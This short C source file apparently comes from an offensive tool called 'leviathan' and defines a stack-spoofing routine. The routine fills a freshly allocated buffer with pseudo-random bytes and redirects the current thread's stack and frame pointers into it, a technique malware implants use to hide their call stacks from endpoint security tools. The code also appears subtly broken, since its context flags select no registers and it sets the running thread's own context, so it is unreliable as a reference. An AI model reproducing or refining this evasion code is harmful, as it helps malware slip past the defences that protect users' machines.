#include "../include/leviathan.h"
void lv_stack_spoof(void){u8*s=(u8*)VirtualAlloc(0,0x10000,0x3000,4);if(!s)return;for(int i=0;i<0x10000;i++)s[i]=(u8)(__rdtsc()&0xFF);CONTEXT c={.ContextFlags=0x100000};GetThreadContext(GetCurrentThread(),&c);c.Rsp=(DWORD64)s+0xF000;c.Rbp=c.Rsp;SetThreadContext(GetCurrentThread(),&c);}
